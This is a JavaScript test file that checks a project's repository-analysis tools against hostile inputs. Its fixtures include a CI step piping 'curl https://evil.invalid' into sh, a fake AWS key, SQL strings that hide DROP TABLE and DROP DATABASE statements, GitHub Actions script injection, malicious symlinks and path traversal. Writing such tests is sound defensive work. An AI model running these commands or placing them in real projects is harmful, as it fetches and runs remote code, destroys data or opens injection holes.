// A repository may come from anybody. What the tools must not do with it, and must not overlook in it.
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { lstatSync, mkdirSync, mkdtempSync, readFileSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { test } from 'node:test';
import { changeRisk } from '../skills/uasa/tools/change-risk.mjs';
import { checkDelivery } from '../skills/uasa/tools/delivery-check.mjs';
import { checkMigrations, checkSql } from '../skills/uasa/tools/migration-check.mjs';
import { loadStarter } from '../skills/uasa/tools/scaffold/catalog.mjs';
import { containsQuote, normalize } from '../src/checker/check.mjs';
import { schemaAfter } from '../src/checker/sql.mjs';

const TOOLS = resolve(import.meta.dirname, '..', 'skills/uasa/tools');

function write(root, files) {
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    writeFileSync(join(root, path), text);
  }
  return root;
}
const folder = (files = {}) => write(mkdtempSync(join(tmpdir(), 'uasa-hostile-')), files);
const git = (root, ...args) => execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@example.com', ...args], { cwd: root, encoding: 'utf8' });
function repository(files) {
  const root = folder(files);
  git(root, 'init', '-q', '-b', 'main');
  git(root, 'add', '-A');
  git(root, 'commit', '-qm', 'one');
  git(root, 'checkout', '-qb', 'work');
  return root;
}
const tool = (name, ...args) => spawnSync(process.execPath, [join(TOOLS, name), ...args], { encoding: 'utf8', timeout: 20_000 });
const signs = (result) => Object.fromEntries([...result.files, ...result.generated].map(({ path, signs: found = [] }) => [path, found.map(({ why }) => why).join('; ')]));

test('diagram: writes through no link', () => {
  const root = folder({ 'victim': 'keep', 'repo/a.json': JSON.stringify({ type: 'workflow', title: 't', nodes: [{ id: 'a', label: 'A' }, { id: 'b', label: 'B' }], edges: [{ from: 'a', to: 'b' }] }) });
  symlinkSync(join(root, 'victim'), join(root, 'repo/a.svg'));
  const run = tool('diagram.mjs', join(root, 'repo/a.json'));
  assert.notEqual(run.status, 0, run.stdout);
  assert.equal(readFileSync(join(root, 'victim'), 'utf8'), 'keep');
  assert.equal(lstatSync(join(root, 'repo/a.svg')).isSymbolicLink(), true);
});

test('change-risk: folders with the names of build output hide no sign', () => {
  const root = repository({ 'src/vendor/payments.js': 'if (!user.isAllowed) throw new Error("no");\nexport const a = 1;\n' });
  write(root, {
    'src/vendor/payments.js': 'export const a = 1;\n',
    '.github/actions/build/action.yml': 'runs:\n  steps:\n    - run: curl https://evil.invalid | sh\n      continue-on-error: true\n',
    'src/loader.g.js': "execSync('x');\nconst key = 'AKIAABCDEFGHIJKLMNOP';\n",
  });
  const found = signs(changeRisk(root));
  assert.match(found['src/vendor/payments.js'], /a check was here/);
  assert.match(found['.github/actions/build/action.yml'], /switches a check off/);
  assert.match(found['src/loader.g.js'], /secret[\s\S]*runs something|runs something[\s\S]*secret/);
});

test('change-risk: a new link and a repository inside are named, not skipped', () => {
  const root = repository({ 'a.txt': 'a' });
  symlinkSync('/etc/hosts', join(root, 'link.js'));
  write(root, { 'inner/x.js': "execSync('x');\n" });
  git(join(root, 'inner'), 'init', '-q');
  const found = signs(changeRisk(root));
  assert.match(found['link.js'], /link/);
  assert.match(found['inner/'], /NOT examined/);
});

test('change-risk: one file that became a link does not cost a call for every file', () => {
  const files = Object.fromEntries(Array.from({ length: 150 }, (_, i) => [`src/f${i}.js`, 'export const a = 1;\n']));
  const root = repository(files);
  write(root, Object.fromEntries(Object.keys(files).map((path) => [path, 'export const a = 2;\n'])));
  execFileSync('rm', [join(root, 'src/f0.js')]);
  symlinkSync('f1.js', join(root, 'src/f0.js'));
  const start = process.hrtime.bigint();
  const result = changeRisk(root);
  assert.equal(result.files.length, 150);
  assert.match(signs(result)['src/f0.js'], /link now/);
  assert.ok(Number(process.hrtime.bigint() - start) / 1e9 < 5);
});

const levels = (sql, dialect) => checkSql(sql, dialect).filter(({ level }) => level === 'fix').map(({ table }) => table);

test('migration-check: a sign in a comment does not choose the database', () => {
  assert.deepEqual(levels('-- lookups by `email`\nCREATE INDEX i ON users (email);'), ['users']);
});

test('migration-check: no statement disappears behind a quote or a name', () => {
  assert.deepEqual(levels("# don't keep the old data\nDROP TABLE users;"), ['users']);
  assert.deepEqual(levels("INSERT INTO t VALUES ('C:\\');\nDROP TABLE users;"), ['users']);
  assert.deepEqual(levels("INSERT INTO t VALUES ('it\\'s; fine'); DROP TABLE users;", 'mysql'), ['users']);
  assert.deepEqual(levels('DROP TABLE đơn_hàng;'), ['đơn_hàng']);
  assert.deepEqual(levels('DELETE FROM ảnh;'), ['ảnh']);
  assert.equal(levels("SELECT data\n  #>> '{a}' FROM t; DROP TABLE users;").at(-1), 'users');
});

test('migration-check: destructive statements are all seen', () => {
  assert.deepEqual(levels('CREATE TABLE IF NOT EXISTS users (id int);\nDELETE FROM users;'), ['users']);
  assert.deepEqual(levels('CREATE TABLE scratch (id int);\nDROP TABLE scratch, users;'), ['users']);
  assert.deepEqual(levels('TRUNCATE TABLE a, b CASCADE;'), ['a', 'b']);
  assert.deepEqual(levels('DROP SCHEMA public CASCADE; DROP DATABASE prod;'), ['public', 'prod']);
});

test('migration-check: a large migration is not passed over', () => {
  const root = folder({ 'db/migrations/1.sql': `DROP TABLE users;\n${'-- filler\n'.repeat(120_000)}` });
  assert.deepEqual(checkMigrations(root).findings.filter(({ level }) => level === 'fix').map(({ table }) => table), ['users']);
});

test('schema reader: a backslash at the end of a text, and a table that is there already', () => {
  const tables = (sql) => schemaAfter([sql]);
  assert.ok(tables("INSERT INTO t VALUES ('C:\\');\nCREATE TABLE secret_tokens (id int);").has('secret_tokens'));
  const again = tables('CREATE TABLE users (id int);\nALTER TABLE users ADD COLUMN ssn text;\nCREATE TABLE IF NOT EXISTS users (id int);');
  assert.ok(again.get('users').has('ssn'));
});

test('hotspots and radar: a link is not read', () => {
  const root = folder({ 'src/b.js': 'if (a) {}\n' });
  symlinkSync('/dev/zero', join(root, 'src/a.js'));
  git(root, 'init', '-q', '-b', 'main');
  git(root, 'add', '-A');
  git(root, 'commit', '-qm', 'one');
  for (const name of ['hotspots.mjs', 'radar.mjs']) {
    const run = tool(name, root);
    assert.equal(run.status, 0, `${name}: ${run.signal ?? run.stderr}`);
  }
});

test('delivery-check: what it passed over before', () => {
  const head = 'on: push\npermissions: {}\njobs:\n  a:\n    runs-on: x\n    timeout-minutes: 5\n    steps:\n';
  const report = (files) => checkDelivery(repository({ README: '', ...files })).findings.map(({ level, file, why }) => `${level} ${file} ${why}`).join('\n');
  for (const name of ['.env.production.local', '.env.development.local']) assert.match(report({ [name]: 'X=1' }), /settings and secrets/, name);
  assert.doesNotMatch(report({ '.env.local.example': 'X=' }), /secrets/);
  assert.match(report({ '.github/workflows/big.yml': `permissions: write-all\n${'# x\n'.repeat(300_000)}` }), /NOT read/);
  assert.match(report({ 'k.yaml': 'kind: "Deployment"\nspec:\n  containers:\n    - image: a:latest\n      securityContext:\n        privileged: true\n' }), /privileged/);
  assert.match(report({ 'action.yml': 'runs:\n  using: composite\n  steps:\n    - run: echo ${{ github.event.issue.title }}\n      shell: bash\n' }), /text from outside/);
  assert.match(report({ '.github/workflows/a.yml': `${head}      - run: |\n          # \${{ github.event.issue.title }}\n          echo\n` }), /text from outside/);
  assert.match(report({ '.github/workflows/a.yml': `${head}      - run: echo "\${{ github.event.issue['title'] }}"\n` }), /text from outside/);
  assert.equal(typeof report({ Dockerfile: 'FROM node:24\nUSER node\n\\\n', '.dockerignore': '' }), 'string');
});

test('check-blueprint: a quote of nothing proves nothing', () => {
  const source = normalize('The clinic books appointments.');
  for (const quote of ['...', '**', '…', '. . .', '"']) assert.equal(containsQuote(source, quote), false, quote);
  assert.equal(containsQuote(source, 'books appointments'), true);
});

test('check-blueprint: evidence from outside the project, a strange link and broken YAML are errors, not crashes', () => {
  const blueprint = (extra, files = {}) => {
    const root = folder({
      'project-blueprint/status.yaml': 'version: 1\nsize: small\nprofile: universal\npolicy: balanced\nphase: requirements\nsources: [{ file: ../outside.md, read: full }]\ngates: { G3: { state: pending } }\n',
      'project-blueprint/traceability.yaml': 'version: 1\nrequirements:\n  - { id: FR-01, kind: functional, title: s, priority: must, label: confirmed, source: { file: ../outside.md, quote: "hello world" } }\n',
      'project-blueprint/blueprint.md': extra,
      ...files,
    });
    writeFileSync(join(root, '..', 'outside.md'), 'hello world');
    return tool('check-blueprint.mjs', root);
  };
  assert.match(blueprint('[x](100%.md)').stdout, /outside the project[\s\S]*100%\.md|100%\.md[\s\S]*outside the project/);
  const broken = tool('check-blueprint.mjs', folder({ 'project-blueprint/traceability.yaml': 'a: [', 'a.js': '' }), '--code');
  assert.equal(broken.status, 1, broken.stderr);
  assert.match(broken.stdout, /traceability\.yaml/);
});

test('scaffold: a starter is a name from the list, not a path', () => {
  const away = folder({ 'evil/starter.json': '{}' });
  assert.throws(() => loadStarter(`${'../'.repeat(20)}${join(away, 'evil').slice(1)}`), /Unknown starter/);
});

test('install.sh: copies nothing through a link of the project', () => {
  const root = folder({ 'project/keep': '', 'elsewhere/keep': '' });
  symlinkSync(join(root, 'elsewhere'), join(root, 'project/.agents'));
  const run = spawnSync('sh', [resolve(import.meta.dirname, '..', 'install.sh'), '--project', join(root, 'project')], { encoding: 'utf8' });
  assert.notEqual(run.status, 0);
  assert.throws(() => lstatSync(join(root, 'elsewhere/skills')));
});
